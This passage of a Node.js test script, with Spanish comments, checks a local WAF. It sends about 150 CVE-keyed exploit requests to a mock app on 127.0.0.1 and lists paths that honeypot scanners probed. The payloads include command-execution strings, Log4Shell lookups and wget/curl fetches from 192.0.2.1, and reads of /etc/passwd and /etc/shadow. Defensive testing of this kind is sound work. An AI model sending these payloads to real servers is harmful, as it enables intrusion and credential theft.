// Las fallas conocidas de `/cve` contra un WAF local, con una app que sí tiene el programa: responde 200 a todo. También el
// uso normal de esos programas, que no se puede tocar. Uso: node test/cves.mjs <waf>
import http from 'node:http'; import { spawn } from 'node:child_process'; import { mkdtempSync, writeFileSync } from 'node:fs'; import { join } from 'node:path'; import { tmpdir } from 'node:os'
process.title = 'waf-cves'
const dir = mkdtempSync(join(tmpdir(), 'waf-cves-'))
writeFileSync(join(dir, 'waf.toml'), `proxy_listen="127.0.0.1:5740"\ncheck_listen="127.0.0.1:5742"\ndata_dir="${dir}/data"\nlists="${dir}"\n[[apps]]\nid="a"\nname="A"\nhosts=["a.co"]\nupstream="127.0.0.1:5741"\nbody="block"\nflood_per_minute=3000\n`)
/** Lo que escanearon en honeypots reales: la app responde 404. */
const NONE = new Set('/mysql.sql /users.sql /backups/mysql.sql /db-2026-01.sql /backup.sql.tar.gz /backup.dump /redis.rdb /prod.db /backup-jan.zip /site_backup.zip /websitebackup.zip /wwwroot.tar.gz /2026-01.zip /serviceAccountKey.json /service-account.yaml /gcloud-service-key.json /config/keys/vertex-sa.json /ssh/id_rsa3 /secrets.txt_production /staging/tokens.txt-hotfix /client_secret.json_backup /config/credentials.yml.enc /gatsby-config.js.old /laravel/config.yml.src /bedrock-credentials.json /bitbucket-pipelines.yml /k8s/deployment.yaml /jenkins/Jenkinsfile /config/environments/production.rb /kibana/api/status /prometheus/api/v1/query /nifi-api/flow/about /redfish/v1/ /info/refs /latest/user-data /phpMyAdmin2/ /_phpmyadmin/ /?phpinfo=1 /?=phpinfo /?rest_route=/gravitysmtp/v1/tests/mock-data&page=x'.split(' '))
/** Estas tampoco existen, y las pide gente, buscadores o la misma página: no cuentan. */
const MISSING = '/env.js /config.js /config.json /manifest.json /sw.js /openapi.json /llms.txt /.well-known/security.txt /feed /kontakt /docs/quickstart.md /assets/Secrets-a1b2c3d4.js /blog/backup-de-mysql /precios.zip /descargas/catalogo.zip /login /api/health /ads.txt /favicon.ico /docs/api-keys'.split(' ')
MISSING.forEach((u) => NONE.add(u))
const app = http.createServer((q, r) => { q.resume(); q.on('error', () => {}); q.on('end', () => r.writeHead(NONE.has(q.url) ? 404 : 200, { 'content-type': 'text/html' }).end('ok')) }).listen(5741, '127.0.0.1')
const waf = spawn(process.argv[2], [join(dir, 'waf.toml')], { stdio: ['ignore', 'ignore', 'inherit'] })
process.on('exit', () => waf.kill())
let n = 0
const ip = () => `100.${64 + (++n >> 16)}.${n >> 8 & 255}.${n & 255}`
const chrome = { host: 'a.co', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36', 'accept-language': 'es', 'sec-fetch-mode': 'cors' }
const call = ([path, o = {}]) => new Promise((ok) => {
  const body = o.json ? JSON.stringify(o.json) : o.body
  const type = o.json ? { 'content-type': 'application/json' } : body && !o.raw ? { 'content-type': 'application/x-www-form-urlencoded' } : {}
  const q = http.request({ port: 5740, host: '127.0.0.1', path, method: o.method ?? (body ? 'POST' : 'GET'), headers: { ...chrome, ...type, ...o.headers, 'x-real-ip': ip() } }, (r) => { r.resume(); r.on('end', () => ok(r.statusCode)) })
  q.on('error', () => ok(0)); q.end(body)
})
for (let i = 0; i < 100 && waf.exitCode === null && !await call(['/']); i++) await new Promise((r) => setTimeout(r, 100))
if (waf.exitCode !== null) throw new Error('El WAF no arrancó')

const ask = (action, data) => new Promise((ok) => { const q = http.request({ socketPath: join(dir, 'data/panel.sock'), path: `/${action}`, method: 'POST' }, (r) => { r.resume(); r.on('end', () => ok(r.statusCode)) }); q.end(JSON.stringify({ app: 'a', ...data })) })
// de fábrica solo registran: aquí, rechazando
for (const id of ['known-address', 'known-flaw', 'known-header']) if (await ask('set-rule', { id, mode: 'deny' }) !== 200) throw new Error(`no hay regla ${id}`)

const P = (path, body = '', o = {}) => [path, { method: 'POST', body, ...o }]
const H = (path, headers, method = 'GET') => [path, { headers, method }]
const JS = (path, json, o = {}) => [path, { method: 'POST', json, ...o }]
const file = (field, name, body = 'x') => ({ raw: true, headers: { 'content-type': 'multipart/form-data; boundary=b' }, body: `--b\r\nContent-Disposition: form-data; name="${field}"; filename="${name}"\r\nContent-Type: text/plain\r\n\r\n${body}\r\n--b--\r\n` })
const xml = (body) => ({ raw: true, headers: { 'content-type': 'application/xml' }, body })

const ATTACKS = {
  'CVE-2012-1823': P('/index.php?-d+allow_url_include%3don+-d+auto_prepend_file%3dphp://input', '<?php system("id"); ?>'),
  'CVE-2014-3704': P('/?q=node&destination=node', 'name[0%20;insert+into+users+(uid,name)+values+(9,%27x%27);#%20%20]=a&name[0]=b&pass=c&form_id=user_login_block'),
  'CVE-2014-6271': H('/cgi-bin/status', { 'user-agent': '() { :; }; echo; /bin/id' }),
  'CVE-2014-8361': P('/picsdesc.xml', '<NewInternalClient>`cd /tmp;wget http://192.0.2.1/x`</NewInternalClient>', { raw: true, headers: { soapaction: 'urn:schemas-upnp-org:service:WANIPConnection:1#AddPortMapping' } }),
  'CVE-2015-2051': H('/HNAP1/', { soapaction: 'http://purenetworks.com/HNAP1/GetDeviceSettings/`id`' }, 'POST'),
  'CVE-2016-10033': P('/contacto', 'name=x&email=%22x%5C%22+-oQ%2Ftmp%2F+-X%2Fvar%2Fwww%2Fx.php++y%22%40a.co&message=hola'),
  'CVE-2016-20016': ['/shell?cd+/tmp;rm+-rf+*;wget+http://192.0.2.1/a'],
  'CVE-2017-10271': P('/wls-wsat/CoordinatorPortType', '<java><object class="java.lang.ProcessBuilder"/></java>', { raw: true, headers: { 'content-type': 'text/xml' } }),
  'CVE-2017-12615': ['/x.jsp/', { method: 'PUT', body: '<% out.print(1); %>' }],
  'CVE-2017-17215': P('/ctrlt/DeviceUpgrade_1', '<NewStatusURL>$(/bin/busybox wget 192.0.2.1)</NewStatusURL>', { raw: true }),
  'CVE-2017-5638': H('/a.action', { 'content-type': "%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)}" }, 'POST'),
  'CVE-2017-7921': ['/Security/users?auth=YWRtaW46MTEK'],
  'CVE-2017-9805': ['/orders/3', { method: 'POST', ...xml('<map><entry><jdk.nashorn.internal.objects.NativeString><flags>0</flags><value class="com.sun.xml.internal.bind.v2.runtime.unmarshaller.Base64Data"><next class="java.lang.ProcessBuilder"><command><string>id</string></command></next></value></jdk.nashorn.internal.objects.NativeString></entry></map>') }],
  'CVE-2017-9841': P('/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', '<?php echo 1;'),
  'CVE-2018-10562': P('/GponForm/diag_Form?images/', 'XWebPageName=diag&diag_action=ping&dest_host=`id`'),
  'CVE-2018-11776': ['/%24%7B%28%23_memberAccess%5B%27allowStaticMethodAccess%27%5D%3Dtrue%29%7D/actionChain1.action'],
  'CVE-2018-1273': P('/users?page=&size=5', 'username[%23this.getClass().forName("java.lang.Runtime").getRuntime().exec("id")]=&password=x'),
  'CVE-2018-13379': ['/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession'],
  'CVE-2018-20062': ['/index.php?s=/index/%5Cthink%5Capp/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=1'],
  'CVE-2018-7600': P('/user/register?element_parents=account/mail/%23value&ajax_form=1', 'form_id=user_register_form&mail[%23post_render][]=exec&mail[%23type]=markup&mail[%23markup]=id'),
  'CVE-2019-11043': ['/index.php/PHP_VALUE%0Aauto_prepend_file=/tmp/a;;;;?' + 'Q'.repeat(300)],
  'CVE-2019-11510': ['/dana-na/../dana/html5acc/guacamole/../../../../../../etc/passwd?/dana/html5acc/guacamole/'],
  'CVE-2019-16759': P('/?routestring=ajax/render/widget_php', 'widgetConfig[code]=echo shell_exec("id"); exit;'),
  'CVE-2019-17558': ['/solr/core/select?q=1&wt=velocity&v.template=custom&v.template.custom=%23set($x=%27%27)+%23set($rt=$x.class.forName(%27java.lang.Runtime%27))'],
  'CVE-2019-17558 config': JS('/solr/core/config', { 'update-queryresponsewriter': { startup: 'lazy', name: 'velocity', class: 'solr.VelocityResponseWriter', 'params.resource.loader.enabled': 'true' } }),
  'CVE-2019-19781': ['/vpn/../vpns/cfg/smb.conf'],
  'CVE-2019-2725': P('/_async/AsyncResponseService', '<x/>', { raw: true }),
  'CVE-2019-3396': JS('/rest/tinymce/1/macro/preview', { contentId: '1', macro: { name: 'widget', params: { url: 'https://www.viddler.com/v/a', _template: 'file:///etc/passwd' } } }),
  'CVE-2019-3396 ajena': JS('/rest/tinymce/1/macro/preview', { contentId: '1', macro: { name: 'widget', params: { url: 'https://www.viddler.com/v/a', _template: 'ftp://192.0.2.1/a.vm' } } }),
  'CVE-2019-9082': ['/index.php?s=index/think%5Capp/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id'],
  'CVE-2020-11514': JS('/wp-json/rankmath/v1/updateMeta', { objectType: 'user', objectID: 1, meta: { wp_capabilities: { administrator: true } } }),
  'CVE-2020-14882': ['/console/css/%252e%252e%252fconsole.portal?_nfpb=true'],
  'CVE-2020-17496': P('/ajax/render/widget_tabbedcontainer_tab_panel', 'subWidgets[0][template]=widget_php&subWidgets[0][config][code]=phpinfo();'),
  'CVE-2020-17530': ['/a.action?id=%25%7b%27test%27%2b(2000%2b20).toString()%7d'],
  'CVE-2020-25078': ['/config/getuser?index=0'],
  'CVE-2020-25213': ['/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php', { method: 'POST', ...file('upload[]', 'x.php', '<?php echo 1;') }],
  'CVE-2020-3452': ['/+CSCOT+/translation-table?type=mst&textdomain=/%2bCSCOE%2b/portal_inc.lua&default-language&lang=../'],
  'CVE-2020-5902': ['/tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp?fileName=/etc/passwd'],
  'CVE-2020-6287': P('/CTCWebService/CTCWebServiceBean/ConfigServlet', '<x/>', { raw: true }),
  'CVE-2020-7961': P('/api/jsonws/invoke', 'cmd={"/expandocolumn/update-column":{}}&defaultData=com.mchange.v2.c3p0.WrapperConnectionPoolDataSource'),
  'CVE-2020-8515': P('/cgi-bin/mainfunction.cgi', 'action=login&keyPath=%27%0A%2fbin%2fcat%24%7bIFS%7d%2fetc%2fpasswd%0A%27&loginUser=a&loginPwd=a'),
  'CVE-2021-20090': P('/images/..%2fapply_abstract.cgi', 'action=start_ping&submit_button=ping.html&ARC_ping_ipaddress=192.0.2.1%0AARC_SYS_TelnetdEnable=1'),
  'CVE-2021-21972': ['/ui/vropspluginui/rest/services/uploadova', { method: 'POST', ...file('uploadFile', 'x.tar') }],
  'CVE-2021-22005': P('/analytics/telemetry/ph/api/hyper/send?_c=&_i=/../../../../etc/cron.d/x', '* * * * * root id', { raw: true }),
  'CVE-2021-22986': JS('/mgmt/shared/authn/login', { bigipAuthCookie: '', loginReference: { link: 'http://localhost/mgmt/tm/access/bundle-install-tasks' }, filePath: '`id`' }),
  'CVE-2021-22205': ['/uploads/user', { method: 'POST', ...file('file', 'a.jpg', 'AT&TFORM\0\0\x03\xafDJVMDIRM(metadata (Copyright "\\\n" . qx{curl http://192.0.2.1} . \\\n" b "))') }],
  'CVE-2021-25646': JS('/druid/indexer/v1/sampler', { type: 'index', spec: { ioConfig: { firehose: { type: 'inline', data: 'x' } }, dataSchema: { parser: { parseSpec: { transformSpec: { filter: { type: 'javascript', function: 'function(value){return java.lang.Runtime.getRuntime().exec("id")}', '': { enabled: true } } } } } } } }),
  'CVE-2021-26084': P('/pages/createpage-entervariables.action', 'queryString=%5cu0027%2b%7bClass.forName%28%5cu0027javax.script.ScriptEngineManager%5cu0027%29%7d%2b%5cu0027'),
  'CVE-2021-26086': ['/s/cfx/_/;/WEB-INF/web.xml'],
  'CVE-2021-26855': H('/ecp/x.js', { cookie: 'X-BEResource=localhost~1942062522' }),
  'CVE-2021-29441': H('/nacos/v1/auth/users?pageNo=1&pageSize=9', { 'user-agent': 'Nacos-Server' }),
  'CVE-2021-3129': JS('/_ignition/execute-solution', { solution: 'Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution', parameters: { viewFile: 'phar:///a' } }),
  'CVE-2021-34473': ['/autodiscover/autodiscover.json?@a.co/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@a.co'],
  'CVE-2021-36260': ['/SDK/webLanguage', { method: 'PUT', body: '<language>$(id>webLib/x)</language>', raw: true }],
  'CVE-2021-40438': ['/?unix:' + 'A'.repeat(5000) + '|http://10.0.0.5/'],
  'CVE-2021-40539': P('/./RestAPI/LogonCustomization', 'methodToCall=previewMobLogo'),
  'CVE-2021-41277': ['/api/geojson?url=file:///etc/passwd'],
  'CVE-2021-41773': ['/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd'],
  'CVE-2021-42013': ['/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/bin/sh', { method: 'POST', body: 'echo; id' }],
  'CVE-2021-43798': ['/public/plugins/alertlist/../../../../../../../../etc/passwd'],
  'CVE-2021-44228': H('/', { 'x-api-version': '${jndi:ldap://192.0.2.1/a}' }),
  'CVE-2021-45046': H('/', { 'user-agent': '${jndi:ldap://127.0.0.1#192.0.2.1:1389/a}' }),
  'CVE-2022-1388': JS('/mgmt/tm/util/bash', { command: 'run', utilCmdArgs: '-c id' }, { headers: { connection: 'close, X-F5-Auth-Token', 'x-f5-auth-token': 'a' } }),
  'CVE-2022-22947': JS('/actuator/gateway/routes/x', { id: 'x', filters: [{ name: 'AddResponseHeader', args: { value: '#{new java.lang.ProcessBuilder("id").start()}' } }] }),
  'CVE-2022-22954': ['/catalog-portal/ui/oauth/verify?error=&deviceUdid=%24%7b%22%66%72%65%65%6d%61%72%6b%65%72%2e%74%65%6d%70%6c%61%74%65%2e%75%74%69%6c%69%74%79%2e%45%78%65%63%75%74%65%22%3f%6e%65%77%28%29%28%22%69%64%22%29%7d'],
  'CVE-2022-22963': H('/functionRouter', { 'spring.cloud.function.routing-expression': 'T(java.lang.Runtime).getRuntime().exec("id")' }, 'POST'),
  'CVE-2022-22965': P('/login', 'class.module.classLoader.resources.context.parent.pipeline.first.pattern=x'),
  'CVE-2022-24086': JS('/rest/V1/guest-carts/a/shipping-information', { addressInformation: { shipping_address: { firstname: '{{var this.getTemplateFilter().filter(foobar)}}', lastname: '{{if this.getTemplateFilter().addAfterFilterCallback(system).filter(id)}}a{{/if}}' } } }),
  'CVE-2022-24112': JS('/apisix/batch-requests', { headers: { 'X-Real-IP': '127.0.0.1' }, pipeline: [{ method: 'PUT', path: '/apisix/admin/routes/x' }] }),
  'CVE-2022-26134': ['/%24%7B%28%23a%3D%40org.apache.commons.io.IOUtils%40toString%28%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29.getInputStream%28%29%29%29%7D/'],
  'CVE-2022-27925': P('/service/extension/backup/mboximport?account-name=admin&ow=2&no-switch=1&append=1', 'PK\x03\x04', { raw: true }),
  'CVE-2022-30525': JS('/ztp/cgi-bin/handler', { command: 'setWanPortSt', proto: 'dhcp', port: '4', vlan_tagged: '1', mtu: '; id;' }),
  'CVE-2022-36804': ['/rest/api/latest/projects/P/repos/r/archive?filename=a&at=b&path=c&prefix=ax%00--exec=%60id%60%00--remote=origin'],
  'CVE-2022-40684': ['/api/v2/cmdb/system/admin/admin', { method: 'PUT', json: { 'ssh-public-key1': '"ssh-rsa AAAA"' }, headers: { 'user-agent': 'Report Runner', forwarded: 'for="[127.0.0.1]:8000";by="[127.0.0.1]:9000";' } }],
  'CVE-2022-41082': ['/autodiscover/autodiscover.json?a@a.co/PowerShell/?X-Rps-CAT=x'],
  'CVE-2022-42889': ['/search?q=%24%7Bscript%3Ajavascript%3Ajava.lang.Runtime.getRuntime().exec(%27id%27)%7D'],
  'CVE-2022-44877': P('/login/index.php?login=$(echo${IFS}aWQ=|base64${IFS}-d|sh)', 'username=root&password=toor'),
  'CVE-2022-46169': H('/remote_agent.php?action=polldata&local_data_ids[0]=6&host_id=1&poller_id=`id`', { 'x-forwarded-for': '127.0.0.1' }),
  'CVE-2022-47945': ['/index.php?lang=../../../../../usr/local/lib/php/pearcmd&+config-create+/<?=1?>+/tmp/x.php'],
  'CVE-2022-47966': P('/SamlResponseServlet', 'SAMLResponse=' + encodeURIComponent(Buffer.from('<Response><ds:Transform Algorithm="http://www.w3.org/TR/1999/REC-xslt-19991116"><xsl:stylesheet xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime"/></ds:Transform></Response>').toString('base64'))),
  'CVE-2023-0669': P('/goanywhere/lic/accept', 'bundle=AAAA$2'),
  'CVE-2023-1389': ['/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(id>/tmp/x)'],
  'CVE-2023-20198': P('/%2577ebui_wsma_http', '<x/>', { raw: true }),
  'CVE-2023-22515': ['/server-info.action?bootstrapStatusProvider.applicationConfig.setupComplete=false'],
  'CVE-2023-22518': ['/json/setup-restore.action?synchronous=true', { method: 'POST', ...file('file', 'x.zip') }],
  'CVE-2023-22527': P('/template/aui/text-inline.vm', "label=\\u0027%2b#request\\u005b\\u0027.KEY_velocity.struts2.context\\u0027\\u005d.internalGet(\\u0027ognl\\u0027).findValue(#parameters.x,{})%2b\\u0027&x=1"),
  'CVE-2023-23752': ['/api/index.php/v1/config/application?public=true'],
  'CVE-2023-26360': P('/cf_scripts/scripts/ajax/ckeditor/plugins/filemanager/iedit.cfc?method=foo&_cfclient=true', '_variables={"_metadata":{"classname":"i/../lib/password.properties"}}'),
  'CVE-2023-27350': ['/app?service=page/SetupCompleted'],
  'CVE-2023-28121': JS('/wp-json/wp/v2/users', { username: 'x', roles: ['administrator'] }, { headers: { 'x-wcpay-platform-checkout-user': '1' } }),
  'CVE-2023-28432': P('/minio/bootstrap/v1/verify', 'a=b'),
  'CVE-2023-32243': P('/wp-admin/admin-ajax.php', 'action=login_or_register_user&eael-resetpassword-submit=true&page_id=1&widget_id=1&eael-resetpassword-nonce=a&eael-pass1=b&eael-pass2=b&rp_login=admin'),
  'CVE-2023-32315': ['/setup/setup-s/%u002e%u002e/%u002e%u002e/user-create.jsp?csrf=a&username=x&isadmin=on'],
  'CVE-2023-34362': H('/moveitisapi/moveitisapi.dll?action=m2', { 'x-silock-transaction': 'folder_add_by_path' }, 'POST'),
  'CVE-2023-3460': P('/register/', 'user_login-7=x&user_email-7=x@a.co&user_password-7=x&wp_c%C3%A0pabilities%5Badministrator%5D=1&form_id=7'),
  'CVE-2023-35078': ['/mifs/aad/api/v2/authorized/users?adminDeviceSpaceId=1'],
  'CVE-2023-3519': ['/gwtest/formssso?event=start&target=' + 'A'.repeat(400)],
  'CVE-2023-38646': JS('/api/setup/validate', { token: 'x', details: { engine: 'h2', details: { db: "zip:/app/metabase.jar!/sample.db;TRACE_LEVEL_SYSTEM_OUT=1;CREATE TRIGGER x BEFORE SELECT ON INFORMATION_SCHEMA.TABLES AS $$//javascript\njava.lang.Runtime.getRuntime().exec('id')$$" } } }),
  'CVE-2023-42793': ['/app/rest/users/id:1/tokens/RPC2', { method: 'POST' }],
  'CVE-2023-46747': P('/tmui/login.jsp', '204\r\nHTTP/1.1', { headers: { 'content-type': 'application/x-www-form-urlencoded' } }),
  'CVE-2023-46805': ['/api/v1/totp/user-backup-code/../../system/system-information'],
  'CVE-2023-48022': JS('/api/jobs/', { entrypoint: 'id', runtime_env: {}, job_id: null }),
  'CVE-2023-49103': ['/apps/graphapi/vendor/microsoft/microsoft-graph/tests/GetPhpInfo.php/.css'],
  'CVE-2023-4966': H('/oauth/idp/.well-known/openid-configuration', { host: 'a'.repeat(4000) }),
  'CVE-2023-50164': ['/upload.action', { method: 'POST', raw: true, headers: { 'content-type': 'multipart/form-data; boundary=b' }, body: '--b\r\nContent-Disposition: form-data; name="Upload"; filename="a.txt"\r\n\r\nx\r\n--b\r\nContent-Disposition: form-data; name="uploadFileName"\r\n\r\n../../x.jsp\r\n--b--\r\n' }],
  'CVE-2023-51467': P('/webtools/control/ProgramExport?USERNAME=&PASSWORD=&requirePasswordChange=Y', 'groovyProgram=x'),
  'CVE-2023-6553': H('/wp-content/plugins/backup-backup/includes/backup-heart.php', { 'content-dir': 'php://filter/x/resource=a' }, 'POST'),
  'CVE-2023-7028': P('/users/password', 'authenticity_token=a&user%5Bemail%5D%5B%5D=ana%40x.co&user%5Bemail%5D%5B%5D=otro%40x.co'),
  'CVE-2024-0012': H('/php/ztp_gate.php/.js.map', { 'x-pan-authcheck': 'off' }),
  'CVE-2024-10924': JS('/wp-json/reallysimplessl/v1/two_fa/skip_onboarding', { user_id: 1, login_nonce: 'x', redirect_to: '/wp-admin/' }),
  'CVE-2024-1709': ['/SetupWizard.aspx/a'],
  'CVE-2024-21887': ['/api/v1/totp/user-backup-code/../../license/keys-status/%3bid%3b'],
  'CVE-2024-21893': P('/dana-ws/saml20.ws', '<soap:Envelope><ds:RetrievalMethod URI="http://127.0.0.1:8090/api/v1/license/keys-status/;id;"/></soap:Envelope>', { raw: true, headers: { 'content-type': 'text/xml' } }),
  'CVE-2024-23897': H('/cli?remoting=false', { session: 'a', side: 'download' }, 'POST'),
  'CVE-2024-24919': P('/clients/MyCRL', 'aCSHELL/../../../../../../../etc/shadow', { raw: true }),
  'CVE-2024-25600': JS('/wp-json/bricks/v1/render_element', { postId: '1', nonce: 'x', element: { name: 'container', settings: { hasLoop: 'true', query: { useQueryEditor: true, queryEditor: 'throw new Exception(`id`);', objectType: 'post' } } } }),
  'CVE-2024-27198': ['/hax?jsp=/app/rest/users;.jsp', { method: 'POST' }],
  'CVE-2024-27956': P('/wp-content/plugins/wp-automatic/inc/csv.php', 'q=INSERT INTO wp_users (user_login) VALUES ("x")&auth=%00&integ=a'),
  'CVE-2024-28000': H('/wp-json/wp/v2/users', { cookie: 'litespeed_hash=aB3dE6; litespeed_role=1' }, 'POST'),
  'CVE-2024-29895': ['/cacti/cmd_realtime.php?1+1&&id+1+1+1'],
  'CVE-2024-3273': ['/cgi-bin/nas_sharing.cgi?user=messagebus&passwd=&cmd=15&system=aWQ='],
  'CVE-2024-3400': H('/global-protect/login.esp', { cookie: 'SESSID=/../../../opt/panlogs/tmp/device_telemetry/minute/a`id`' }),
  'CVE-2024-34102': JS('/rest/V1/guest-carts/1/estimate-shipping-methods', { address: { totalsReader: { collectorList: { totalCollector: { sourceData: { data: 'http://192.0.2.1/x.xml', dataIsURL: true, options: 12345678 } } } } } }),
  'CVE-2024-36401': ['/geoserver/wfs?service=WFS&version=2.0.0&request=GetPropertyValue&typeNames=a&valueReference=exec(java.lang.Runtime.getRuntime(),%27id%27)'],
  'CVE-2024-3721': ['/device.rsp?opt=sys&cmd=___S_O_S_T_R_E_A_MAX___&mdb=sos&mdc=cd%20%2Ftmp%3Bid'],
  'CVE-2024-38856': P('/webtools/control/forgotPassword/ProgramExport', 'groovyProgram=throw+new+Exception("id".execute().text)'),
  'CVE-2024-4040': ['/WebInterface/function/?command=zip&c2f=abcd&path=%3CINCLUDE%3E/etc/passwd%3C/INCLUDE%3E&names=/a'],
  'CVE-2024-4040 sesiones': ['/WebInterface/function/?command=zip&c2f=abcd&path=%3CINCLUDE%3Esessions.obj%3C/INCLUDE%3E&names=/a'],
  'CVE-2024-4577': P('/php-cgi/php-cgi.exe?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input', '<?php echo 1;'),
  'CVE-2024-4879': ['/login.do?jvar_page_title=%3Cstyle%3E%3Cj:jelly%20xmlns:j=%22jelly%22%20xmlns:g=%27glide%27%3E%3Cg:evaluate%3Egs.addErrorMessage(7*7);%3C/g:evaluate%3E%3C/j:jelly%3E%3C/style%3E'],
  'CVE-2024-50623': H('/Synchronization', { vlsync: 'ADD;l=Ab1234-RQ0258;n=VLTrader;v=5.7.0.0;path=..\\..\\autorun\\x' }, 'POST'),
  'CVE-2024-53677': ['/upload.action', { method: 'POST', raw: true, headers: { 'content-type': 'multipart/form-data; boundary=b' }, body: '--b\r\nContent-Disposition: form-data; name="Upload"; filename="a.txt"\r\n\r\nx\r\n--b\r\nContent-Disposition: form-data; name="top.UploadFileName"\r\n\r\n../../x.jsp\r\n--b--\r\n' }],
  'CVE-2024-56145': ['/?--templatesPath=ftp://192.0.2.1:2121/'],
  'CVE-2025-0108': ['/unauth/%252e%252e/php/ztp_gate.php/PAN_help/x.css'],
  'CVE-2025-11953': JS('/open-url', { url: 'calc.exe' }),
  'CVE-2025-1974': JS('/networking/v1/ingresses', { kind: 'AdmissionReview', request: { object: { kind: 'Ingress', metadata: { annotations: { 'nginx.ingress.kubernetes.io/auth-url': 'http://a/#;\nssl_engine /proc/1/fd/9;' } } } } }),
  'CVE-2025-24813': ['/x/session.session', { method: 'PUT', body: '\xac\xed', raw: true, headers: { 'content-range': 'bytes 0-5/10' } }],
  'CVE-2025-24893': ['/bin/get/Main/SolrSearch?media=rss&text=%7d%7d%7d%7b%7basync%20async%3dfalse%7d%7d%7b%7bgroovy%7d%7dprintln(1)%7b%7b%2fgroovy%7d%7d%7b%7b%2fasync%7d%7d'],
  'CVE-2025-25257': H('/api/fabric/device/status', { authorization: "Bearer x'/**/or/**/1=1;--" }),
  'CVE-2025-29927': H('/admin', { 'x-middleware-subrequest': 'middleware:middleware:middleware:middleware:middleware' }),
  'CVE-2025-30208': ['/@fs/etc/passwd?raw??'],
  'CVE-2025-31125': ['/@fs/app/.env?inline&import'],
  'CVE-2025-31161': H('/WebInterface/function/?command=getUserList&serverGroup=MainUsers&c2f=1111', { authorization: 'AWS4-HMAC-SHA256 Credential=crushadmin/', cookie: 'CrushAuth=1743113839577_vD96EZ70ONL6xAd1DAJhXMZYMn1111' }),
  'CVE-2025-31324': ['/developmentserver/metadatauploader?CONTENTTYPE=MODEL&CLIENT=1', { method: 'POST', ...file('file', 'x.jsp') }],
  'CVE-2025-3248': JS('/api/v1/validate/code', { code: '@exec("raise Exception(__import__(\'os\').popen(\'id\').read())")\ndef f():\n  pass' }),
  'CVE-2025-32432': JS('/index.php?p=admin/actions/assets/generate-transform', { assetId: 11, handle: { width: 1, height: 1, 'as session': { class: 'craft\\behaviors\\FieldLayoutBehavior', '__class': 'GuzzleHttp\\Psr7\\FnStream', '__construct()': [[]], _fn_close: 'phpinfo' } } }),
  'CVE-2025-4123': ['/public/..%2F%5cexample.com%2f%3f%2f..%2f..'],
  'CVE-2025-47812': P('/loginok.html', 'username=anonymous%00]]%0dlocal+h+%3d+io.popen("id")%0dlocal+r+%3d+h%3aread("*a")%0d--&password='),
  'CVE-2025-48703': P('/myuser/index.php?module=filemanager&acc=changePerm', 'fileName=.bashrc&currentPath=/home/a/&t_total=`id`'),
  'CVE-2025-49113': ['/?_task=settings&_remote=1&_from=edit-!";i:0;O:16:"Crypt_GPG_Engine":0:{}&_id=&_uploadid=upload1&_action=upload'.replaceAll('"', '%22').replaceAll('{', '%7B').replaceAll('}', '%7D'), { method: 'POST', ...file('_file[]', 'a.png') }],
  'CVE-2025-53770': P('/_layouts/15/ToolPane.aspx?DisplayMode=Edit&a=/ToolPane.aspx', 'MSOTlPn_DWP=x', { headers: { referer: 'http://a.co/_layouts/SignOut.aspx' } }),
  'CVE-2025-54068': JS('/livewire/update', { components: [{ snapshot: '{}', updates: { x: [{ a: ['', { class: 'GuzzleHttp\\Psr7\\FnStream', s: 'clctn' }] }, { s: 'arr' }] } }] }),
  'CVE-2025-54236': JS('/rest/default/V1/guest-carts/a/order', { paymentMethod: { paymentData: { context: { urlBuilder: { session: { sessionConfig: { savePath: 'media/customer_address/s/e' } } } } } } }),
  'CVE-2025-55182': JS('/', { then: '$1:__proto__:then', status: 'resolved_model', _response: { _formData: { get: '$1:constructor:constructor' } } }, { headers: { 'next-action': 'x' } }),
  'CVE-2025-5777': P('/p/u/doAuthentication.do', 'login'),
  'CVE-2025-61757': P('/iam/governance/applicationmanagement/api/v1/applications/groovyscriptstatus;.wadl', 'import groovy.transform.ASTTest', { raw: true }),
  'CVE-2025-61882': P('/OA_HTML/configurator/UiServlet', 'redirectFromJsp=1&getUiType=<?xml version="1.0"?><initialize><param name="return_url">http://192.0.2.1:7201</param></initialize>'),
  'CVE-2025-61882 SyncServlet': P('/OA_HTML/SyncServlet', 'a=1'),
  'CVE-2025-64446': JS('/api/v2.0/cmdb/system/admin%3f/../../../../../cgi-bin/fwbcgi', { data: { name: 'x' } }, { headers: { cgiinfo: 'eyJ1c2VybmFtZSI6ImFkbWluIn0=' } }),
  'CVE-2025-68613': JS('/rest/workflows', { nodes: [{ parameters: { value: "={{ (function(){ return this.process.mainModule.require('child_process').execSync('id').toString() })() }}" } }] }),
  'CVE-2026-109618': ['/index.php', { method: 'POST', raw: true, headers: { 'content-type': 'multipart/form-data; boundary=b' }, body: '--b\r\nContent-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\nx\r\n--b--\r\n' }],
  'CVE-2026-1281': ['/mifs/c/appstore/fob/3/5/sha256:kid=1,st=theValue%20%20,et=1,h=gPath%5B%60id%60%5D/x.ipa'],
  'CVE-2026-132165': ['/core/install.php?rewrite=ok&langcode=en'],
  'CVE-2026-140097': ['/@id/__vite-browser-external:%60);%7D%7D;x'],
  'CVE-2026-142748': ['/(a(%E2%80%9Cx%E2%80%9D))/Default.aspx'.replace('))/', '))/%E2%80%9C/')],
  'CVE-2026-19598': P('/wp-admin/admin-ajax.php?action=pods_admin&meta-box-loader=1', 'method=save_user'),
  'CVE-2026-33017': JS('/api/v1/build_public_tmp/1/flow', { data: { nodes: [{ data: { node: { template: { code: { value: 'import os' } } } } }] } }),
  'CVE-2026-39987': H('/terminal/ws', { 'sec-websocket-version': '13' }),
